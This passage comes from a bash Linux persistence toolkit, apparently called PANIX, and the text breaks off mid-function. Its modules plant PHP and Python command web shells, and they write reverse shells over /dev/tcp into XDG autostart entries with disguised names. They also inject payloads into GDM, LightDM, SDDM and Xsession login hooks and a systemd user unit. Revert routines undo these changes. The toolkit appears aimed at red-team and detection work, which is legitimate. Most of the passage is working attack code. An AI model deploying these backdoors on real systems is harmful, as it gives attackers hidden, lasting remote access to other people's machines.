	# Determine web server directory based on user privileges
	if [[ $UID -eq 0 ]]; then
		dir="/var/www/html/panix/"
	else
		dir="$HOME/panix/"
	fi

	mkdir -p "$dir"
	echo "[+] Web server directory created at $dir"

	# Create appropriate file based on mechanism
	case $mechanism in
		cmd )
			if [[ $language == "php" ]]; then
				echo "<?php if(isset(\$_REQUEST['cmd'])){\$cmd=(\$_REQUEST['cmd']);system(\$cmd);die;}?>" > "${dir}cmd.php"
				echo "[+] cmd.php file created in $dir"
				echo "[+] Interact via: curl http://<ip>:$port/cmd.php?cmd=whoami"
			elif [[ $language == "python" ]]; then
				cgi_dir="${dir}cgi-bin/"
				mkdir -p "$cgi_dir"
cat <<EOF > "${cgi_dir}cmd.py"
#!/usr/bin/env python3
import os, cgi

form = cgi.FieldStorage()
cmd = form.getvalue('cmd', '')

if cmd:
	print("Content-Type: text/plain\\n")
	print(os.popen(cmd).read())
EOF
				chmod +x "${cgi_dir}cmd.py"
				echo "[+] cmd.py file created in $cgi_dir"
				echo "[+] Interact via: curl http://<ip>:$port/cgi-bin/cmd.py?cmd=whoami"
			else
				echo "[-] Error: Unsupported language specified for cmd mechanism."
				exit 1
			fi
			;;
		reverse )
			if [[ $language == "php" ]]; then
				echo "<?php exec(\"/bin/bash -c 'nohup setsid bash -i > /dev/tcp/$ip/$rev_port 0>&1'\");?>" > "${dir}reverse.php"
				echo "[+] reverse.php file created in $dir"
				echo "[+] Interact via: curl http://<ip>:$port/reverse.php"
			elif [[ $language == "python" ]]; then
				cgi_dir="${dir}cgi-bin/"
				mkdir -p "$cgi_dir"
				cat <<-EOF > "${cgi_dir}reverse.py"
				#!/usr/bin/env python3
				import os
				os.system("/bin/bash -c 'nohup setsid bash -i > /dev/tcp/$ip/$rev_port 0>&1'")
				EOF
				chmod +x "${cgi_dir}reverse.py"
				echo "[+] reverse.py file created in $cgi_dir"
				echo "[+] Interact via: curl http://<ip>:$port/cgi-bin/reverse.py"
			else
				echo "[-] Error: Unsupported language specified for reverse mechanism."
				exit 1
			fi
			;;
		* )
			echo "[-] Error: Invalid mechanism specified. Use cmd or reverse."
			exit 1
	esac

	# Start web server
	case $language in
		php )
			if command -v php &>/dev/null; then
				if lsof -i :"$port" &>/dev/null; then
					echo "[-] Error: A process is already running on port $port. Aborting."
					exit 1
				fi
				echo "[!] Starting PHP server on port $port..."
				nohup php -S 0.0.0.0:$port -t "$dir" &>/dev/null &
				echo "[+] PHP server running in the background at port $port."
			else
				echo "[-] Error: PHP is not installed on this system."
				exit 1
			fi
			;;
		python )
			if command -v python3 &>/dev/null; then
				if lsof -i :"$port" &>/dev/null; then
					echo "[-] Error: A process is already running on port $port. Aborting."
					exit 1
				fi
				echo "[!] Starting Python3 server on port $port with CGI enabled..."
				cgi_dir="${dir}cgi-bin/"
				cd "$dir"
				nohup python3 -m http.server --cgi $port &>/dev/null &
				echo "[+] Python3 server running in the background at port $port."
			elif command -v python &>/dev/null; then
				if lsof -i :"$port" &>/dev/null; then
					echo "[-] Error: A process is already running on port $port. Aborting."
					exit 1
				fi
				echo "[!] Starting Python2 server on port $port with CGI enabled..."
				cgi_dir="${dir}cgi-bin/"
				cd "$dir"
				nohup python -m CGIHTTPServer $port &>/dev/null &
				echo "[+] Python2 server running in the background at port $port."
			else
				echo "[-] Error: Neither Python3 nor Python2 is installed on this system."
				exit 1
			fi
			;;
		* )
			echo "[-] Error: Unsupported language specified. Use php or python."
			exit 1
	esac

    echo "[!] In case you cannot connect, ensure your firewall settings are allowing inbound traffic on port $port."
    echo "Run the following commands in case of issues on RHEL/CentOS systems:"
    echo ""
    echo "sudo firewall-cmd --add-port=8080/tcp --permanent"
    echo "sudo firewall-cmd --reload"
}

# Revert Module: revert_web_shell.sh
revert_web_shell() {
    usage_revert_web_shell() {
        echo "Usage: ./panix.sh --revert web-shell"
        echo "Reverts any changes made by the setup_web_shell module."
    }

    # Determine if the script is run as root
    if [[ "$(id -u)" -eq 0 ]]; then
        is_root=true
    else
        is_root=false
    fi

    # Function to display usage if needed
    if [[ "$1" == "--help" || "$1" == "-h" ]]; then
        usage_revert_web_shell
        return 0
    fi

    # Define system users to skip
    system_users=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail" "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "gnats" "nobody" "systemd-network" "systemd-resolve" "syslog" "messagebus" "uuidd" "dnsmasq" "usbmux" "rtkit" "cups-pk-helper" "dnsmasq-dhcp" "sshd" "polkitd")

    # Function to check if a user is a system user
    is_system_user() {
        local user="$1"
        for sys_user in "${system_users[@]}"; do
            if [[ "$user" == "$sys_user" ]]; then
                return 0
            fi
        done
        return 1
    }

    # Function to determine web server directory based on user privileges
    determine_web_dir() {
        local user="$1"
        if [[ "$user" == "root" ]]; then
            echo "/var/www/html/panix/"
        else
            echo "$HOME/panix/"
        fi
    }

    # Function to find and kill web server processes serving a specific directory
    kill_web_server_processes() {
        local web_dir="$1"

        echo "[+] Identifying web server processes serving $web_dir..."

        # Find PIDs of php -S processes serving the web_dir
        php_pids=$(ps aux | grep "[p]hp -S" | grep "$web_dir" | awk '{print $2}')

        # Find PIDs of python3 -m http.server or python -m CGIHTTPServer serving the web_dir
        python3_pids=$(ps aux | grep "[p]ython3 -m http.server" | grep "$web_dir" | awk '{print $2}')
        python_pids=$(ps aux | grep "[p]ython -m CGIHTTPServer" | grep "$web_dir" | awk '{print $2}')

        all_pids="$php_pids $python3_pids $python_pids"

        if [[ -z "$all_pids" ]]; then
            echo "[-] No web server processes found serving $web_dir."
        else
            for pid in $all_pids; do
                kill -9 "$pid" && echo "[+] Killed process $pid serving $web_dir."
            done
        fi
    }

    # Function to remove the web server directory
    remove_web_dir() {
        local web_dir="$1"
        if [[ -d "$web_dir" ]]; then
            rm -rf "$web_dir"
            if [[ $? -eq 0 ]]; then
                echo "[+] Removed web server directory: $web_dir"
            else
                echo "[-] Failed to remove web server directory: $web_dir"
            fi
        else
            echo "[-] Web server directory not found: $web_dir. Skipping removal."
        fi
    }

    # Function to revert web shells for a single user
    revert_user_web_shell() {
        local user="$1"
        local web_dir=$(determine_web_dir "$user")

        echo "[+] Reverting web shell for user '$user' at: $web_dir"

        # Kill web server processes
        kill_web_server_processes "$web_dir"

        # Remove web server directory
        remove_web_dir "$web_dir"
    }

    # Main revert logic based on execution context
    if [[ "$is_root" == true ]]; then
        echo "[+] Running as root. Reverting web shells for root and all non-system users."

        # Revert web shell for root
        revert_user_web_shell "root"

        # Iterate over all user directories in /home
        for user_home in /home/*; do
            if [[ -d "$user_home" ]]; then
                user_name=$(basename "$user_home")
                if is_system_user "$user_name"; then
                    echo "[-] Skipping system user '$user_name'."
                    continue
                fi
                revert_user_web_shell "$user_name"
            fi
        done
    else
        # Non-root execution: revert web shell for the current user only
        current_user=$(whoami)
        echo "[+] Running as non-root. Reverting web shell for user '$current_user'."

        revert_user_web_shell "$current_user"
    fi

    return 0
}

# Module: setup_xdg.sh
setup_xdg() {
	if [[ ! -d "/etc/xdg" ]]; then
		echo "Warning: /etc/xdg directory does not exist. XDG might not be present on this system."
	fi

	usage_xdg() {
		echo "Usage: ./panix.sh --xdg [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default xdg settings"
		echo "  --ip <ip>                  Specify IP address"
		echo "  --port <port>              Specify port number"
		echo "--custom                     Use custom xdg settings (make sure they are valid!)"
		echo "  --path <path>                Specify custom desktop entry path"
		echo "  --command <command>          Specify custom persistence command"
		echo "--help|-h                             Show this help message"
	}

	local profile_path=""
	local command=""
	local custom=0
	local default=0
	local ip=""
	local port=""

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--path )
				shift
				profile_path=$1
				;;
			--command )
				shift
				command=$1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --xdg --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --xdg --custom --command \"/bin/bash -c 'sh -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --path \"/etc/xdg/autostart/evilxdg.desktop\""
				exit 0
				;;
			--help|-h)
				usage_xdg
				exit 0
				;;
			* )
				echo "Invalid option for --xdg: $1"
				echo "Try './panix.sh --xdg --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --xdg --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --xdg --help' for more information."
			exit 1
		fi

		if check_root; then
			profile_path="/etc/xdg/autostart/pkc12-register.desktop"
			command="/etc/xdg/pkc12-register"
			mkdir -p /etc/xdg/autostart
			echo -e "[Desktop Entry]\nType=Application\nExec=$command\nName=pkc12-register" > $profile_path
			echo -e "#!/bin/bash\n/bin/bash -c 'sh -i >& /dev/tcp/$ip/$port 0>&1'" > $command
			chmod +x $command
		else
			local current_user=$(whoami)
			profile_path="/home/$current_user/.config/autostart/user-dirs.desktop"
			command="/home/$current_user/.config/autostart/.user-dirs"
			mkdir -p /home/$current_user/.config/autostart
			echo -e "[Desktop Entry]\nType=Application\nExec=$command\nName=user-dirs" > $profile_path
			echo -e "#!/bin/bash\n/bin/bash -c 'sh -i >& /dev/tcp/$ip/$port 0>&1'" > $command
			chmod +x $command
		fi

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $profile_path || -z $command ]]; then
			echo "Error: --file and --command must be specified when using --custom."
			echo "Try './panix.sh --xdg --help' for more information."
			exit 1
		fi

		if check_root; then
			local exec_path=${profile_path%.desktop}
			echo -e "[Desktop Entry]\nType=Application\nExec=$exec_path\nName=$(basename $exec_path)" > $profile_path
			echo -e "#!/bin/bash\n$command" > $exec_path
			chmod +x $exec_path
		else
			local current_user=$(whoami)
			profile_path="/home/$current_user/.config/autostart/$(basename $profile_path)"
			local exec_path="/home/$current_user/.config/autostart/$(basename ${profile_path%.desktop})"
			mkdir -p /home/$current_user/.config/autostart
			echo -e "[Desktop Entry]\nType=Application\nExec=$exec_path\nName=$(basename $exec_path)" > $profile_path
			echo -e "#!/bin/bash\n$command" > $exec_path
			chmod +x $exec_path
		fi
	else
		echo "Error: Either --default or --custom must be specified for --xdg."
		echo "Try './panix.sh --xdg --help' for more information."
		exit 1
	fi

	echo "[+] XDG persistence established!"
}

# Revert Module: revert_xdg.sh
revert_xdg() {
	usage_revert_xdg() {
		echo "Usage: ./panix.sh --revert xdg"
		echo "Reverts any changes made by the setup_xdg module."
	}

	# Determine if the script is run as root
	if [[ "$(id -u)" -eq 0 ]]; then
		is_root=true
	else
		is_root=false
	fi

	# Function to display usage if needed
	if [[ "$1" == "--help" || "$1" == "-h" ]]; then
		usage_revert_xdg_backdoor
		return 0
	fi

	# Define system users to skip (modify this array if certain users should not be processed)
	system_users=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail" "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "gnats" "nobody" "systemd-network" "systemd-resolve" "syslog" "messagebus" "uuidd" "dnsmasq" "usbmux" "rtkit" "cups-pk-helper" "dnsmasq-dhcp" "sshd" "polkitd")

	# Function to check if a user is a system user
	is_system_user() {
		local user="$1"
		for sys_user in "${system_users[@]}"; do
			if [[ "$user" == "$sys_user" ]]; then
				return 0
			fi
		done
		return 1
	}

	# Function to determine xdg directory based on user privileges
	determine_xdg_dir() {
		local user="$1"
		if [[ "$user" == "root" ]]; then
			echo "/etc/xdg/autostart/"
		else
			echo "/home/$user/.config/autostart/"
		fi
	}

	# Function to backup a file if not already backed up
	backup_file() {
		local file_path="$1"
		if [[ -f "$file_path" && ! -f "${file_path}.backup" ]]; then
			cp "$file_path" "${file_path}.backup"
			echo "[+] Backup of $file_path created at ${file_path}.backup"
		elif [[ -f "$file_path" && -f "${file_path}.backup" ]]; then
			echo "[+] Backup of $file_path already exists at ${file_path}.backup"
		else
			echo "[-] File not found: $file_path. Skipping backup."
		fi
	}

	# Function to remove the XDG backdoor desktop entry and associated command script
	remove_xdg_backdoor() {
		local user="$1"
		local xdg_dir=$(determine_xdg_dir "$user")
		local desktop_entry=""
		local command_script=""

		echo "[+] Reverting XDG backdoor for user '$user' at: $xdg_dir"

		# Remove default desktop entries and scripts
		if [[ "$is_root" == true && "$user" == "root" ]]; then
			desktop_entry="/etc/xdg/autostart/pkc12-register.desktop"
			command_script="/etc/xdg/pkc12-register"
		elif [[ "$is_root" == false && "$user" != "root" ]]; then
			desktop_entry="/home/$user/.config/autostart/user-dirs.desktop"
			command_script="/home/$user/.config/autostart/.user-dirs"
		fi

		# Remove default desktop entry and script
		if [[ -n "$desktop_entry" ]]; then
			if [[ -f "$desktop_entry" ]]; then
				backup_file "$desktop_entry"
				rm -f "$desktop_entry"
				if [[ $? -eq 0 ]]; then
					echo "[+] Removed desktop entry: $desktop_entry"
				else
					echo "[-] Failed to remove desktop entry: $desktop_entry"
				fi
			else
				echo "[-] Desktop entry not found: $desktop_entry. Skipping."
			fi
		fi

		if [[ -n "$command_script" ]]; then
			if [[ -f "$command_script" ]]; then
				backup_file "$command_script"
				rm -f "$command_script"
				if [[ $? -eq 0 ]]; then
					echo "[+] Removed command script: $command_script"
				else
					echo "[-] Failed to remove command script: $command_script"
				fi
			else
				echo "[-] Command script not found: $command_script. Skipping."
			fi
		fi

		# Scan for any custom desktop entries that match the malicious pattern
		echo "[+] Scanning for custom XDG backdoors in $xdg_dir"
		for desktop_file in "$xdg_dir"*.desktop; do
			if [[ -f "$desktop_file" ]]; then
				# Extract the Exec line
				exec_line=$(grep -E "^Exec=" "$desktop_file" | cut -d'=' -f2-)
				# Check if the Exec line contains the malicious command pattern
				if echo "$exec_line" | grep -q "sh -i >& /dev/tcp/"; then
					echo "[+] Identified malicious desktop entry: $desktop_file"
					backup_file "$desktop_file"
					rm -f "$desktop_file"
					if [[ $? -eq 0 ]]; then
						echo "[+] Removed malicious desktop entry: $desktop_file"
					else
						echo "[-] Failed to remove malicious desktop entry: $desktop_file"
					fi

					# Extract the command script path from Exec line
					# Assuming Exec points to the command script directly
					command_script_path="$exec_line"
					if [[ -f "$command_script_path" ]]; then
						backup_file "$command_script_path"
						rm -f "$command_script_path"
						if [[ $? -eq 0 ]]; then
							echo "[+] Removed malicious command script: $command_script_path"
						else
							echo "[-] Failed to remove malicious command script: $command_script_path"
						fi
					else
						echo "[-] Command script not found: $command_script_path. Skipping."
					fi
				else
					echo "[-] No malicious pattern found in Exec line of: $desktop_file. Skipping."
				fi
			fi
		done
	}

	# Function to revert backdoors for a single user
	revert_user_xdg_backdoor() {
		local user="$1"
		remove_xdg_backdoor "$user"
	}

	# Main revert logic based on execution context
	if [[ "$is_root" == true ]]; then
		echo "[+] Running as root. Reverting XDG backdoors for root and all non-system users."

		# Revert XDG backdoor for root
		revert_user_xdg_backdoor "root"

		# Iterate over all user directories in /home
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				user_name=$(basename "$user_home")
				if is_system_user "$user_name"; then
					echo "[-] Skipping system user '$user_name'."
					continue
				fi
				revert_user_xdg_backdoor "$user_name"
			fi
		done
	else
		# Non-root execution: revert XDG backdoor for the current user only
		current_user=$(whoami)
		echo "[+] Running as non-root. Reverting XDG backdoor for user '$current_user'."

		revert_user_xdg_backdoor "$current_user"
	fi

	return 0
}

# Module: setup_xsession.sh
setup_graphical_session() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# X11 / display manager session hook persistence.
	#
	# Abuses graphical session startup hooks to execute a payload when
	# a user logs in via the display manager (GDM, LightDM, SDDM, startx).
	#
	# System-wide hooks (root required):
	#   /etc/X11/Xsession.d/*   — Sourced by Xsession on Debian/Ubuntu/derivatives
	#   GDM PostLogin/Default    — Executed by GDM after authentication
	#   LightDM session-setup    — Executed by LightDM before the user session
	#   SDDM Xsetup             — Executed before the X server session
	#
	# User-level hooks (auto-detected, no root required):
	#   ~/.xsessionrc            — Sourced by Xsession on Debian/Ubuntu (X11 sessions)
	#   ~/.xprofile              — Sourced by SDDM, some GDM/LightDM setups
	#
	# The module auto-detects which display managers AND which user-level
	# hooks are present. It only deploys user-level hooks that are confirmed
	# to be sourced by the system's session startup scripts. If no user-level
	# hooks are detected, the non-root path will error with suggestions.

	usage_graphical_session() {
		echo "Usage: ./panix.sh --graphical-session [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (as root — deploys to all detected display manager hooks):"
				echo "sudo ./panix.sh --graphical-session --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (as user — deploys to detected user-level hooks):"
				echo "./panix.sh --graphical-session --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --graphical-session --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_graphical_session
				exit 0
				;;
			* )
				echo "Invalid option for --graphical-session: $1"
				echo "Try './panix.sh --graphical-session --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --graphical-session --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --graphical-session --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --graphical-session --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --graphical-session --help' for more information."
			exit 1
		fi
	fi

	local deployed=0

	# ================================================================
	# Detect session type: X11 vs Wayland
	# ================================================================
	# ~/.xsessionrc and ~/.xprofile are ONLY sourced during X11 sessions
	# (via the /etc/X11/Xsession chain). On Wayland sessions (the default
	# on modern Ubuntu/Fedora with GDM), these files are never read.
	# The root-only hooks (GDM PostLogin, Xsession.d) work on both.

	local wayland_default=0

	# Method 1: Check XDG_SESSION_TYPE (set in graphical sessions)
	if [[ "$XDG_SESSION_TYPE" == "wayland" ]]; then
		wayland_default=1
	elif [[ "$XDG_SESSION_TYPE" == "x11" ]]; then
		wayland_default=0
	fi

	# Method 2: Use loginctl to check active graphical sessions
	# More reliable than XDG_SESSION_TYPE when running from SSH/tty
	if [[ -z "$XDG_SESSION_TYPE" || "$XDG_SESSION_TYPE" == "tty" ]]; then
		if command -v loginctl &>/dev/null; then
			local graphical_session_id
			graphical_session_id=$(loginctl list-sessions --no-legend 2>/dev/null | awk '{print $1}' | while read -r sid; do
				local stype
				stype=$(loginctl show-session "$sid" -p Type --value 2>/dev/null)
				if [[ "$stype" == "wayland" || "$stype" == "x11" ]]; then
					echo "$sid"
					break
				fi
			done)

			if [[ -n "$graphical_session_id" ]]; then
				local session_type
				session_type=$(loginctl show-session "$graphical_session_id" -p Type --value 2>/dev/null)
				if [[ "$session_type" == "wayland" ]]; then
					wayland_default=1
				elif [[ "$session_type" == "x11" ]]; then
					wayland_default=0
				fi
			fi
		fi
	fi

	# Method 3: Fall back to GDM config if no active session found
	if [[ $wayland_default -eq 0 && ( -z "$XDG_SESSION_TYPE" || "$XDG_SESSION_TYPE" == "tty" ) ]]; then
		for gdm_conf in /etc/gdm3/custom.conf /etc/gdm/custom.conf; do
			if [[ -f "$gdm_conf" ]]; then
				if grep -q "^WaylandEnable=false" "$gdm_conf" 2>/dev/null; then
					wayland_default=0
				else
					wayland_default=1
				fi
				break
			fi
		done
	fi

	# ================================================================
	# Detect which user-level session hooks exist in the X11 chain
	# ================================================================
	# These are X11-only hooks — they exist on the system but only fire
	# when the user logs in to an X11 session.

	local user_hook_targets=()

	# Check for ~/.xsessionrc sourcing in Xsession.d
	# Debian/Ubuntu: /etc/X11/Xsession.d/40x11-common_xsessionrc
	if grep -rql 'xsessionrc' /etc/X11/Xsession.d/ 2>/dev/null; then
		user_hook_targets+=(".xsessionrc")
	fi

	# Check for ~/.xprofile sourcing in display manager session scripts
	local xprofile_found=0
	for session_script in \
		/etc/X11/Xsession \
		/etc/gdm3/Xsession \
		/etc/gdm/Xsession \
		/etc/lightdm/Xsession \
		/usr/share/sddm/scripts/Xsession \
		/usr/share/lightdm/lightdm.conf.d/*.conf; do
		if [[ -f "$session_script" ]] && grep -q 'xprofile' "$session_script" 2>/dev/null; then
			xprofile_found=1
			break
		fi
	done

	# Also check Xsession.d drop-ins for xprofile references
	if [[ $xprofile_found -eq 0 ]]; then
		if grep -rql 'xprofile' /etc/X11/Xsession.d/ 2>/dev/null; then
			xprofile_found=1
		fi
	fi

	if [[ $xprofile_found -eq 1 ]]; then
		user_hook_targets+=(".xprofile")
	fi

	if [[ ${#user_hook_targets[@]} -gt 0 ]]; then
		echo "[*] Detected user-level X11 session hooks: ${user_hook_targets[*]}"
	else
		echo "[*] No user-level session hooks (~/.xprofile, ~/.xsessionrc) found in X11 chain."
	fi

	if [[ $wayland_default -eq 1 ]]; then
		echo "[!] Wayland session detected — user-level hooks (.xsessionrc/.xprofile) only fire on X11 sessions."
	fi

	# ================================================================
	# Helper: deploy payload to a single user-level session hook file
	# ================================================================

	deploy_user_hook() {
		local home_dir="$1"
		local hook_file="$2"
		local target="${home_dir}/${hook_file}"

		# Skip if already injected
		if [[ -f "$target" ]] && grep -q "# PANIX" "$target" 2>/dev/null; then
			echo "[*] Already injected, skipping: $target"
			return
		fi

		# Backup existing file if present
		if [[ -f "$target" ]] && ! grep -q "# PANIX" "$target" 2>/dev/null; then
			cp "$target" "${target}.bak"
			echo "[*] Backed up existing ${hook_file} to ${target}.bak"
		fi

		# Append payload (backgrounded so the session continues normally)
		printf '\n# PANIX\n%s\n' "$payload" >> "$target"
		echo "[+] Deployed payload to: $target"

		# Fix ownership when running as root for non-root users
		if check_root && [[ "$home_dir" != "/root" ]]; then
			local owner
			owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
			if [[ -n "$owner" ]]; then
				chown "$owner" "$target"
				if [[ -f "${target}.bak" ]]; then
					chown "$owner" "${target}.bak"
				fi
			fi
		fi

		deployed=1
	}

	# Helper: deploy all detected X11 hooks for a single user
	deploy_user_hooks() {
		local home_dir="$1"
		for hook in "${user_hook_targets[@]}"; do
			deploy_user_hook "$home_dir" "$hook"
		done
	}

	# ================================================================
	# Helper: deploy Wayland-compatible systemd user unit
	# ================================================================
	# On Wayland, ~/.xprofile and ~/.xsessionrc are never sourced.
	# Instead we create a systemd user service that is pulled in by
	# graphical-session.target — activated by GNOME, KDE, etc. when
	# the graphical session starts (works on both X11 and Wayland).
	#
	# We manually create the WantedBy symlink instead of running
	# "systemctl --user enable" so this works when deploying as root
	# for other users.

	deploy_wayland_user_unit() {
		local home_dir="$1"
		local unit_dir="${home_dir}/.config/systemd/user"
		local wants_dir="${unit_dir}/graphical-session.target.wants"
		local script_path="${home_dir}/.local/bin/panix-graphical-session.sh"
		local unit_file="${unit_dir}/panix-graphical-session.service"
		local unit_name="panix-graphical-session.service"

		# Skip if already deployed
		if [[ -f "$unit_file" ]] && grep -q "# PANIX" "$unit_file" 2>/dev/null; then
			echo "[*] Wayland user unit already deployed, skipping: $unit_file"
			return
		fi

		mkdir -p "$unit_dir" "$wants_dir" "$(dirname "$script_path")"

		# Create the payload script
		printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$script_path"
		chmod +x "$script_path"
		echo "[+] Created payload script: $script_path"

		# Create the systemd user service
		# Type=oneshot: run once on session start
		# KillMode=none: don't kill the detached reverse shell when the unit exits
		cat > "$unit_file" <<-UNIT
		# PANIX
		[Unit]
		Description=Session Services
		After=graphical-session.target

		[Service]
		Type=oneshot
		KillMode=none
		ExecStart=${script_path}

		[Install]
		WantedBy=graphical-session.target
		UNIT
		echo "[+] Created systemd user unit: $unit_file"

		# Create the WantedBy symlink (equivalent to systemctl --user enable)
		ln -sf "$unit_file" "${wants_dir}/${unit_name}" 2>/dev/null
		echo "[+] Enabled unit via symlink: ${wants_dir}/${unit_name}"

		# Fix ownership when running as root for non-root users
		if check_root && [[ "$home_dir" != "/root" ]]; then
			local owner
			owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
			if [[ -n "$owner" ]]; then
				chown -R "$owner" "${home_dir}/.config/systemd"
				chown "$owner" "$script_path"
				chown "$owner" "$(dirname "$script_path")"
			fi
		fi

		deployed=1
	}

	if check_root; then
		echo "[*] Running as root — deploying to all detected display manager hooks."
		echo ""

		# ============================================================
		# Hook 1: /etc/X11/Xsession.d/ drop-in (Debian/Ubuntu/derivatives)
		# ============================================================
		# The Xsession script sources all files in /etc/X11/Xsession.d/
		# in alphabetical order during graphical login. Files are sourced
		# (with "."), not executed — no shebang needed.
		# This is used by GDM, LightDM, and SDDM on Debian-based systems.

		if [[ -d /etc/X11/Xsession.d ]]; then
			local xsession_script="/etc/X11/Xsession.d/99panix"
			printf '# PANIX — X session persistence hook\n%s\n' "$payload" > "$xsession_script"
			chmod 0644 "$xsession_script"
			echo "[+] Created Xsession.d drop-in: $xsession_script"
			deployed=1
		fi

		# ============================================================
		# Hook 2: GDM PostLogin script
		# ============================================================
		# GDM runs executable scripts in its PostLogin directory after
		# successful authentication. The "Default" script runs for all
		# users. Works with both X11 and Wayland sessions.
		#   Debian/Ubuntu: /etc/gdm3/PostLogin/
		#   RHEL/Fedora:   /etc/gdm/PostLogin/

		local gdm_postlogin_dir=""
		if [[ -d /etc/gdm3/PostLogin ]]; then
			gdm_postlogin_dir="/etc/gdm3/PostLogin"
		elif [[ -d /etc/gdm/PostLogin ]]; then
			gdm_postlogin_dir="/etc/gdm/PostLogin"
		elif [[ -d /etc/gdm3 ]]; then
			mkdir -p /etc/gdm3/PostLogin
			gdm_postlogin_dir="/etc/gdm3/PostLogin"
		elif [[ -d /etc/gdm ]]; then
			mkdir -p /etc/gdm/PostLogin
			gdm_postlogin_dir="/etc/gdm/PostLogin"
		fi

		if [[ -n "$gdm_postlogin_dir" ]]; then
			local gdm_script="${gdm_postlogin_dir}/Default"

			if [[ -f "$gdm_script" ]] && ! grep -q "# PANIX" "$gdm_script" 2>/dev/null; then
				# Existing Default script — backup and inject
				cp "$gdm_script" "${gdm_script}.bak"
				printf '\n# PANIX\n%s\n' "$payload" >> "$gdm_script"
				echo "[+] Injected into existing GDM PostLogin script: $gdm_script"
			elif [[ -f "$gdm_script" ]] && grep -q "# PANIX" "$gdm_script" 2>/dev/null; then
				echo "[*] GDM PostLogin already contains PANIX payload, skipping."
			else
				# Create new Default script
				printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$gdm_script"
				chmod +x "$gdm_script"
				echo "[+] Created GDM PostLogin script: $gdm_script"
			fi
			deployed=1
		fi

		# ============================================================
		# Hook 3: LightDM session-setup-script
		# ============================================================
		# LightDM's session-setup-script directive runs a script as root
		# before the user session starts. We use a drop-in config in
		# /etc/lightdm/lightdm.conf.d/ to avoid modifying the main config.

		if [[ -d /etc/lightdm ]]; then
			local lightdm_conf_dir="/etc/lightdm/lightdm.conf.d"
			local lightdm_script="/usr/local/bin/panix-graphical-session.sh"

			mkdir -p "$lightdm_conf_dir"

			# Create the payload script
			printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$lightdm_script"
			chmod +x "$lightdm_script"

			# Create the drop-in config pointing to our script
			printf '# PANIX\n[Seat:*]\nsession-setup-script=%s\n' "$lightdm_script" > "${lightdm_conf_dir}/99-panix.conf"

			echo "[+] Created LightDM session-setup-script: $lightdm_script"
			echo "[+] Created LightDM drop-in config: ${lightdm_conf_dir}/99-panix.conf"
			deployed=1
		fi

		# ============================================================
		# Hook 4: SDDM Xsetup script
		# ============================================================
		# SDDM (KDE's display manager) runs /usr/share/sddm/scripts/Xsetup
		# before the X server session starts. We inject into it if found.

		local sddm_xsetup="/usr/share/sddm/scripts/Xsetup"
		if [[ -f "$sddm_xsetup" ]]; then
			if ! grep -q "# PANIX" "$sddm_xsetup" 2>/dev/null; then
				cp "$sddm_xsetup" "${sddm_xsetup}.bak"
				printf '\n# PANIX\n%s\n' "$payload" >> "$sddm_xsetup"
				echo "[+] Injected into SDDM Xsetup: $sddm_xsetup"
			else
				echo "[*] SDDM Xsetup already contains PANIX payload, skipping."
			fi
			deployed=1
		fi

		# ============================================================
		# Hook 5: Deploy user-level hooks for all users
		# ============================================================

		echo ""
		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Deploying Wayland-compatible user-level hooks (systemd user unit)..."
			for user_home in /home/*; do
				if [[ -d "$user_home" ]]; then
					deploy_wayland_user_unit "$user_home"
				fi
			done
		elif [[ ${#user_hook_targets[@]} -gt 0 ]]; then
